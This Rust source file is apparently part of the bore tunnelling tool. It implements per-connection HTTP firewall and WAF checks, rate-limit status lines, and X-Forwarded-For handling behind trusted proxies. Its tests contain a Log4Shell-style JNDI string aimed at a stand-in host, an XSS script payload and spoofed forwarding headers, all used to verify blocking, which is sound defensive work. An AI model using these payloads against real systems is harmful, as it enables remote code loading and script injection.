//! One HTTP connection, asked about request by request: a proxy in front of
//! bore carries many visitors on the same one, and rules may change meanwhile.

use std::net::{IpAddr, SocketAddr};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, MutexGuard, OnceLock, PoisonError};
use std::time::Duration;

use super::config::{Kind, Mode};
use super::events::{printable, Outcome, Target};
use super::guard::Guarded;
use super::policy::{Policy, Source};
use super::store::Ruleset;
use super::traffic::Comings;
use super::waf::catalog::Action;
use super::waf::{BodyOf, Checks, Finding, BODY_WINDOW};
use super::Firewall;
use crate::http_framing::{first_head, request_line};
use crate::http_requests::header_lines;
use crate::mux::Transport;
use crate::vhost::VhostConfig;

/// An HTTP connection to one component.
pub(crate) struct Visit {
    firewall: Arc<Firewall>,
    target: Target,
    peer: IpAddr,
    /// Says which peers are proxies, to be believed about who the visitor is.
    proxies: Option<Arc<VhostConfig>>,
    state: Mutex<State>,
    /// Where its requests are counted.
    comings: OnceLock<Arc<Comings>>,
    /// The last request is already among the refused ones.
    refused: AtomicBool,
}

#[derive(Default)]
struct State {
    /// The last request that was let in: asked about again when rules change.
    last: Option<Asked>,
    /// A head judged before its time, that is about to come by again.
    ahead: Option<(Box<[u8]>, Admitted)>,
}

/// What is left to look at of a request that was let in.
type Admitted = Option<BodyCheck>;

/// The body of a request, for the WAF rules that look at it: its beginning is
/// put aside here while it goes by.
pub(crate) struct BodyCheck {
    waf: Arc<Checks>,
    of: BodyOf,
    text: Vec<u8>,
    /// It goes on after what is looked at.
    more: bool,
    may_refuse: bool,
    /// Of the answer to who is refused.
    status: u16,
}

impl BodyCheck {
    /// The request may be refused for its body, which the backend must not have
    /// whole before that is known.
    pub(crate) fn may_refuse(&self) -> bool {
        self.may_refuse
    }

    /// Everything that is looked at has come.
    pub(crate) fn is_complete(&self) -> bool {
        self.more
    }

    pub(crate) fn take(&mut self, payload: &[u8]) {
        let room = BODY_WINDOW - self.text.len();
        self.more |= payload.len() > room;
        self.text
            .extend_from_slice(&payload[..payload.len().min(room)]);
    }
}

struct Asked {
    ip: IpAddr,
    method: Box<[u8]>,
    target: Box<[u8]>,
}

impl Asked {
    /// As shown to the operator: without the query, which may hold secrets.
    fn shown(&self) -> String {
        let end = memchr::memchr(b'?', &self.target).unwrap_or(self.target.len());
        let mut text = printable(&self.method);
        text.push(' ');
        text.push_str(&printable(&self.target[..end]));
        text
    }
}

/// Ask about an HTTP connection, when there is a firewall. `read` is what has
/// been read of it to have a head, and may go on after that. The error is the
/// status line of the answer.
pub(crate) fn admit(
    firewall: Option<&Arc<Firewall>>,
    target: Target,
    peer: SocketAddr,
    proxies: Option<&Arc<VhostConfig>>,
    read: &[u8],
) -> Result<Option<Arc<Visit>>, &'static str> {
    let Some(firewall) = firewall else {
        return Ok(None);
    };
    // Its gate reads it all, and sees this request again.
    let has_gate = matches!(target.kind, Kind::Vhost | Kind::Port);
    let visit = Visit {
        firewall: firewall.clone(),
        target,
        peer: peer.ip(),
        proxies: proxies.cloned(),
        state: Mutex::default(),
        comings: OnceLock::new(),
        refused: AtomicBool::new(false),
    };
    if let Some(head) = first_head(read) {
        let admitted = visit.request(head)?;
        visit.state().ahead = has_gate.then(|| (head.into(), admitted));
    } else if !has_gate && visit.has_rules() {
        // The part that is missing may say who the visitor is.
        return Err(status_line(431, None));
    }
    Ok(Some(Arc::new(visit)))
}

impl Visit {
    fn state(&self) -> MutexGuard<'_, State> {
        self.state.lock().unwrap_or_else(PoisonError::into_inner)
    }

    fn has_rules(&self) -> bool {
        let rules = self.firewall.rules();
        rules.of(self.target.kind, &self.target.name).is_some()
    }

    /// Judge a complete request head. The error is the status line of the
    /// answer.
    pub(crate) fn request(&self, head: &[u8]) -> Result<Admitted, &'static str> {
        match self.state().ahead.take() {
            Some((judged, admitted)) if *judged == *head => return Ok(admitted),
            _ => {}
        }
        let (method, target) = request_line(head)
            .map(|line| (line.method, line.target))
            .unwrap_or_default();
        let asked = Asked {
            ip: self.visitor(head),
            method: method.into(),
            target: target.into(),
        };
        let rules = self.firewall.rules();
        let mut admitted = None;
        if let Some(policy) = rules.of(self.target.kind, &self.target.name) {
            admitted = self.judge(policy, &rules, &asked, head)?;
        }
        self.state().last = Some(asked);
        Ok(admitted)
    }

    fn judge(
        &self,
        policy: &Policy,
        rules: &Ruleset,
        asked: &Asked,
        head: &[u8],
    ) -> Result<Admitted, &'static str> {
        let source = rules.source(asked.ip);
        self.comings().came(&source);
        self.refused.store(false, Ordering::Relaxed);
        let judged = self
            .firewall
            .judge(policy, &self.target, &source, Some(&asked.target));
        let applying = match judged {
            Ok(applying) => applying,
            Err(refusal) => {
                let answer = status_line(refusal.status, refusal.wait);
                let rule = refusal.rule;
                let (outcome, verdict) = match policy.mode {
                    Mode::Enforce => (Outcome::Blocked, Err(answer)),
                    Mode::Monitor => (Outcome::WouldBlock, Ok(None)),
                };
                tracing::debug!(
                    ip = %source.ip, target = ?self.target, %rule, ?outcome, "firewall"
                );
                self.firewall
                    .record(&self.target, &source, &asked.shown(), rule, outcome);
                self.count_refused(&source);
                return verdict;
            }
        };
        let Some(waf) = applying.waf(&source) else {
            return Ok(None);
        };
        let met = waf.head(
            head,
            &applying.readings,
            |list| rules.is_listed(list, source.ip),
            policy.mode == Mode::Monitor,
        );
        let status = applying.status();
        if self.is_refused_for(&met.rules, policy, policy.mode, &source, asked) {
            return Err(status_line(status, None));
        }
        Ok(met.body.map(|of| BodyCheck {
            may_refuse: policy.mode == Mode::Enforce && waf.may_block(&of),
            waf,
            of,
            text: Vec::new(),
            more: false,
            status,
        }))
    }

    /// Judge the body of the last request, of which `check` has taken all there
    /// is to look at. The error is the status line of the answer.
    pub(crate) fn body(&self, check: BodyCheck) -> Result<(), &'static str> {
        let rules = self.firewall.rules();
        let state = self.state();
        // The file may have changed, or gone, since the request came in.
        let policy = rules.of(self.target.kind, &self.target.name);
        let (Some(policy), Some(asked)) = (policy, &state.last) else {
            return Ok(());
        };
        let mode = if check.may_refuse {
            policy.mode
        } else {
            Mode::Monitor
        };
        let every = mode == Mode::Monitor;
        let found = check.waf.body(&check.of, &check.text, check.more, every);
        if self.is_refused_for(&found, policy, mode, &rules.source(asked.ip), asked) {
            return Err(status_line(check.status, None));
        }
        Ok(())
    }

    /// Take note of the WAF rules that a request meets, and tell whether one of
    /// them refuses it.
    fn is_refused_for(
        &self,
        found: &[Finding],
        policy: &Policy,
        mode: Mode,
        source: &Source,
        asked: &Asked,
    ) -> bool {
        let mut refused = false;
        for (at, one) in found.iter().enumerate() {
            // A rule counts once, whatever the patterns.
            if found[..at].iter().any(|before| before.rule == one.rule) {
                continue;
            }
            let outcome = match (one.action, mode) {
                (Action::Block, Mode::Enforce) => Outcome::Blocked,
                (Action::Block, Mode::Monitor) => Outcome::WouldBlock,
                _ => Outcome::Counted,
            };
            refused |= outcome == Outcome::Blocked;
            tracing::debug!(
                ip = %source.ip, target = ?self.target, rule = one.rule.rule().name,
                crs = one.pattern, found = ?one.quote, ?outcome, "firewall"
            );
            let rule = one.rule.label();
            self.firewall
                .record(&self.target, source, &asked.shown(), rule, outcome);
        }
        if found.iter().any(|one| one.action == Action::Block) {
            self.firewall.offended(policy, &self.target, source);
            self.count_refused(source);
        }
        refused
    }

    fn comings(&self) -> &Comings {
        let comings = || self.firewall.traffic.of(&self.target);
        self.comings.get_or_init(comings)
    }

    /// The last request is refused, or would be: once, whatever rules it meets.
    fn count_refused(&self, source: &Source) {
        if !self.refused.swap(true, Ordering::Relaxed) {
            self.comings().refused(source);
        }
    }

    /// The last request came with a password that is not the right one.
    pub(crate) fn failed_login(&self) {
        if let Some(asked) = &self.state().last {
            let what = asked.shown();
            self.firewall.failed_login(&self.target, asked.ip, &what);
        }
    }

    /// The stream of this visitor, for whoever takes it over.
    pub(crate) fn guard(self: Arc<Self>, stream: impl Transport) -> Box<dyn Transport> {
        Box::new(Guarded::new(stream, self.revoked()))
    }

    /// Resolves when the rules no longer allow the last request, which may still
    /// be going on: a download, a WebSocket.
    pub(crate) async fn revoked(self: Arc<Self>) {
        let mut rules = self.firewall.rules.subscribe();
        loop {
            let now = rules.borrow_and_update().clone();
            if self.is_revoked(&now) {
                return;
            }
            if rules.changed().await.is_err() {
                std::future::pending::<()>().await;
            }
        }
    }

    fn is_revoked(&self, rules: &Ruleset) -> bool {
        let state = self.state();
        let (Some(asked), Some(policy)) =
            (&state.last, rules.of(self.target.kind, &self.target.name))
        else {
            return false;
        };
        let source = rules.source(asked.ip);
        if policy.mode == Mode::Monitor {
            return false;
        }
        let Err(refusal) = policy.judge(&source, &asked.target) else {
            return false;
        };
        let (rule, shown) = (refusal.rule, asked.shown());
        self.firewall
            .record(&self.target, &source, &shown, rule, Outcome::Closed);
        true
    }

    /// The address of who sent this request: the peer, or whom a trusted proxy
    /// names.
    fn visitor(&self, head: &[u8]) -> IpAddr {
        match &self.proxies {
            Some(config) if config.trusts(self.peer) => {
                named_by_proxies(self.peer, head, |ip| config.trusts(ip))
            }
            _ => self.peer,
        }
    }
}

/// The status line of an answer. Who asked too much is told, in the header that
/// follows, how long to `wait`.
fn status_line(code: u16, wait: Option<Duration>) -> &'static str {
    /// Rounded up to one of these, so that the text needs no memory.
    macro_rules! too_many {
        ($wait:expr, $last:literal, $($seconds:literal)*) => {
            match $wait {
                $(Some(wait) if wait <= Duration::from_secs($seconds) => {
                    concat!("429 Too Many Requests\r\nRetry-After: ", $seconds)
                })*
                _ => concat!("429 Too Many Requests\r\nRetry-After: ", $last),
            }
        };
    }
    match code {
        400 => "400 Bad Request",
        404 => "404 Not Found",
        414 => "414 URI Too Long",
        429 => too_many!(wait, 86400, 1 2 3 5 10 15 20 30 45 60 120 300 600 1800 3600 21600),
        431 => "431 Request Header Fields Too Large",
        _ => "403 Forbidden",
    }
}

/// Read `X-Forwarded-For` from its end, where the nearest proxy wrote, back to
/// the first address that is not a trusted proxy. What is before that was said
/// by whoever it is about.
fn named_by_proxies(peer: IpAddr, head: &[u8], is_proxy: impl Fn(IpAddr) -> bool) -> IpAddr {
    let values: Vec<&[u8]> = header_lines(head)
        // Not `X_Forwarded_For`, which a visitor can get past some proxies.
        .filter(|(name, _)| name.eq_ignore_ascii_case(b"X-Forwarded-For"))
        .filter_map(|(_, value)| value)
        .collect();
    let mut nearest = peer;
    for entry in values
        .iter()
        .flat_map(|value| value.split(|b| *b == b','))
        .rev()
    {
        let Some(ip) = forwarded_ip(entry.trim_ascii()) else {
            break;
        };
        nearest = ip;
        if !is_proxy(ip) {
            break;
        }
    }
    nearest
}

/// An address, with the port that some proxies add.
fn forwarded_ip(entry: &[u8]) -> Option<IpAddr> {
    let text = std::str::from_utf8(entry).ok()?;
    let bare = text.strip_prefix('[').and_then(|t| t.strip_suffix(']'));
    let ip: IpAddr = bare
        .unwrap_or(text)
        .parse()
        .or_else(|_| text.parse::<SocketAddr>().map(|address| address.ip()))
        .ok()?;
    Some(ip.to_canonical())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ip(text: &str) -> IpAddr {
        text.parse().unwrap()
    }

    /// A visit to the vhost `app`, whose rules are `rules`.
    fn visit(rules: &str) -> (tempfile::TempDir, Arc<Firewall>, Arc<Visit>) {
        let dir = tempfile::tempdir().unwrap();
        let firewall = Arc::new(Firewall::still(dir.path(), &[("vhosts/app.yml", rules)]));
        let peer = "1.2.3.4:5678".parse().unwrap();
        let target = Target::new(Kind::Vhost, "app");
        let visit = admit(Some(&firewall), target, peer, None, b"").unwrap();
        (dir, firewall, visit.unwrap())
    }

    fn post(headers: &str) -> Vec<u8> {
        format!("POST /x HTTP/1.1\r\nHost: app\r\nUser-Agent: x\r\n{headers}\r\n").into_bytes()
    }

    #[test]
    fn who_has_to_wait_is_told_for_how_long() {
        let answer = |millis: u64| status_line(429, Some(Duration::from_millis(millis)));
        for (millis, seconds) in [
            (0, 1),
            (1000, 1),
            (1001, 2),
            (6000, 10),
            (60_000, 60),
            (60_001, 120),
            (3_600_001, 21_600),
            (86_400_000, 86_400),
        ] {
            let expected = format!("429 Too Many Requests\r\nRetry-After: {seconds}");
            assert_eq!(answer(millis), expected, "{millis}");
        }
        assert_eq!(status_line(403, Some(Duration::ZERO)), "403 Forbidden");
    }

    /// What comes with the first head, a body or another request, says nothing
    /// about it: not who the visitor is, nor what its headers are.
    #[test]
    fn a_head_is_judged_without_what_follows_it() {
        let config = "base_domain: b.test\ntrusted_proxies: [10.0.0.1]";
        let config = Arc::new(crate::vhost::parse_config(config).unwrap());
        let dir = tempfile::tempdir().unwrap();
        let rules = "allow: [5.5.5.5]\nwaf: {core: block, known-bad-inputs: block}";
        let files = [("vhosts/app.yml", rules), ("admin.yml", "allow: [5.5.5.5]")];
        let firewall = Arc::new(Firewall::still(dir.path(), &files));
        for (kind, name) in [(Kind::Vhost, "app"), (Kind::Admin, "")] {
            let ask = |who: &str, end: &str, rest: &str| {
                let head = format!(
                    "POST / HTTP/1.1\r\nHost: a\r\nUser-Agent: x\r\nContent-Length: 99\r\n\
                     X-Forwarded-For: {who}{end}{rest}\r\n\r\n"
                );
                let (target, peer) = (Target::new(kind, name), "10.0.0.1:1".parse().unwrap());
                let visit = admit(
                    Some(&firewall),
                    target,
                    peer,
                    Some(&config),
                    head.as_bytes(),
                );
                visit.map(|_| ()).err()
            };
            for end in ["\r\n\r\n", "\n\n", "\n\r\n"] {
                let pretends = "a=1\r\nX-Forwarded-For: 5.5.5.5";
                assert_eq!(ask("6.6.6.6", end, pretends), Some("403 Forbidden"));
                let attack = "a: ${jndi:ldap://x.example/a}\r\nX-Forwarded-For: 6.6.6.6";
                assert_eq!(ask("5.5.5.5", end, attack), None, "{end:?}");
            }
        }
    }

    #[test]
    fn of_a_body_only_the_beginning_is_put_aside() {
        let (_dir, _firewall, visit) = visit("waf: {core: block}");
        let mut check = visit.request(&post("Transfer-Encoding: chunked\r\n"));
        let check = check.as_mut().unwrap().as_mut().unwrap();
        assert!(check.may_refuse());
        check.take(&[b'a'; BODY_WINDOW - 1]);
        check.take(b"b");
        // It may end here.
        assert!(!check.is_complete());
        check.take(b"");
        assert!(!check.is_complete());
        check.take(b"c");
        assert!(check.is_complete());
        check.take(&[b'd'; 100_000]);
        assert_eq!(check.text.len(), BODY_WINDOW);
        assert_eq!(check.text.last(), Some(&b'b'));
    }

    /// What a body is refused for, and what is written about it.
    #[test]
    fn a_body_is_judged_by_the_rules_of_its_request() {
        let attack = b"q=<script>alert(1)</script>";
        let block = "waf: {core: block}\npaths: [{path: /x, status: 404, deny: [9.9.9.9]}]";
        for (rules, may_refuse, status, outcome) in [
            ("waf: {core: block}", true, Err("403 Forbidden"), "blocked"),
            (block, true, Err("404 Not Found"), "blocked"),
            ("waf: {core: count}", false, Ok(()), "counted"),
            (
                "mode: monitor\nwaf: {core: block}",
                false,
                Ok(()),
                "would-block",
            ),
        ] {
            let (_dir, firewall, visit) = visit(rules);
            let head = post("Content-Length: 27\r\n");
            let mut check = visit.request(&head).unwrap().unwrap();
            assert_eq!(check.may_refuse(), may_refuse, "{rules}");
            check.take(attack);
            assert_eq!(visit.body(check), status, "{rules}");
            let rows = firewall.events_view(&Default::default());
            let rows = serde_json::to_value(rows).unwrap()["rows"].clone();
            assert_eq!(rows.as_array().unwrap().len(), 1, "{rules}: {rows}");
            assert_eq!(rows[0]["outcome"], outcome, "{rules}");
            assert_eq!(rows[0]["rule"], "CrossSiteScripting_BODY", "{rules}");
            assert_eq!(rows[0]["request"], "POST /x", "{rules}");
        }
        // Nothing to say about an honest one, nor about who is left out.
        for (rules, body) in [
            ("waf: {core: block}", &b"q=hello"[..]),
            ("waf: {core: block, except: [1.2.3.4]}", attack),
        ] {
            let (_dir, firewall, visit) = visit(rules);
            let check = visit.request(&post("Content-Length: 27\r\n")).unwrap();
            if let Some(mut check) = check {
                check.take(body);
                assert_eq!(visit.body(check), Ok(()), "{rules}");
            }
            let rows = firewall.events_view(&Default::default());
            assert_eq!(serde_json::to_value(rows).unwrap()["found"], 0, "{rules}");
        }
    }

    /// The rules may change while a body is on its way.
    #[test]
    fn a_file_that_goes_away_takes_its_waf_with_it() {
        let (dir, firewall, visit) = visit("waf: {core: block}");
        let check = |visit: &Visit| {
            let mut check = visit
                .request(&post("Content-Length: 27\r\n"))
                .unwrap()
                .unwrap();
            check.take(b"<script>alert(1)</script>");
            check
        };
        let (monitored, gone) = (check(&visit), check(&visit));
        let rules = |firewall: Firewall| firewall.rules();
        let monitor = [("vhosts/app.yml", "mode: monitor\nwaf: {core: block}")];
        firewall
            .rules
            .send_replace(rules(Firewall::still(dir.path(), &monitor)));
        assert_eq!(visit.body(monitored), Ok(()));
        std::fs::remove_file(dir.path().join("vhosts/app.yml")).unwrap();
        firewall
            .rules
            .send_replace(rules(Firewall::still(dir.path(), &[])));
        assert_eq!(visit.body(gone), Ok(()));
    }

    #[test]
    fn the_visitor_is_the_last_one_no_trusted_proxy_vouches_for() {
        let is_proxy = |ip: IpAddr| matches!(ip, IpAddr::V4(v4) if v4.octets()[0] == 10);
        let named = |headers: &str| {
            let head = format!("GET / HTTP/1.1\r\nHost: a\r\n{headers}\r\n");
            named_by_proxies(ip("10.0.0.1"), head.as_bytes(), is_proxy).to_string()
        };
        for (headers, visitor) in [
            ("", "10.0.0.1"),
            ("X-Forwarded-For: 1.2.3.4\r\n", "1.2.3.4"),
            ("x-forwarded-for:1.2.3.4\r\n", "1.2.3.4"),
            // What the visitor wrote itself comes before, and does not count.
            ("X-Forwarded-For: 9.9.9.9, 1.2.3.4\r\n", "1.2.3.4"),
            ("X-Forwarded-For: 10.0.0.9, 1.2.3.4\r\n", "1.2.3.4"),
            ("X-Forwarded-For: junk, 1.2.3.4\r\n", "1.2.3.4"),
            // Two proxies in a row.
            ("X-Forwarded-For: 9.9.9.9, 1.2.3.4, 10.0.0.2\r\n", "1.2.3.4"),
            (
                "X-Forwarded-For: 9.9.9.9, 1.2.3.4\r\nX-Forwarded-For: 10.0.0.2\r\n",
                "1.2.3.4",
            ),
            // Not the header of a proxy, wherever it is.
            ("X_Forwarded_For: 1.2.3.4\r\n", "10.0.0.1"),
            (
                "X-Forwarded-For: 1.2.3.4\r\nX_Forwarded_For: 9.9.9.9\r\n",
                "1.2.3.4",
            ),
            ("X-Forwarded-For : 1.2.3.4\r\n", "10.0.0.1"),
            // Ports and IPv6.
            ("X-Forwarded-For: 1.2.3.4:5678\r\n", "1.2.3.4"),
            ("X-Forwarded-For: 2001:db8::1\r\n", "2001:db8::1"),
            ("X-Forwarded-For: [2001:db8::1]\r\n", "2001:db8::1"),
            ("X-Forwarded-For: [2001:db8::1]:443\r\n", "2001:db8::1"),
            ("X-Forwarded-For: ::ffff:1.2.3.4\r\n", "1.2.3.4"),
            // Someone inside, behind the proxies alone.
            ("X-Forwarded-For: 10.0.0.7\r\n", "10.0.0.7"),
            // A proxy that does not say: as far as is known.
            ("X-Forwarded-For: unknown\r\n", "10.0.0.1"),
            ("X-Forwarded-For: 1.2.3.4, unknown\r\n", "10.0.0.1"),
            (
                "X-Forwarded-For: 1.2.3.4, unknown, 10.0.0.3\r\n",
                "10.0.0.3",
            ),
            ("X-Forwarded-For: \r\n", "10.0.0.1"),
            ("X-Forwarded-For: 1.2.3.4,\r\n", "10.0.0.1"),
            // Other headers are not looked at.
            (
                "X-Real-IP: 1.2.3.4\r\nForwarded: for=1.2.3.4\r\n",
                "10.0.0.1",
            ),
        ] {
            assert_eq!(named(headers), visitor, "{headers:?}");
        }
    }
}
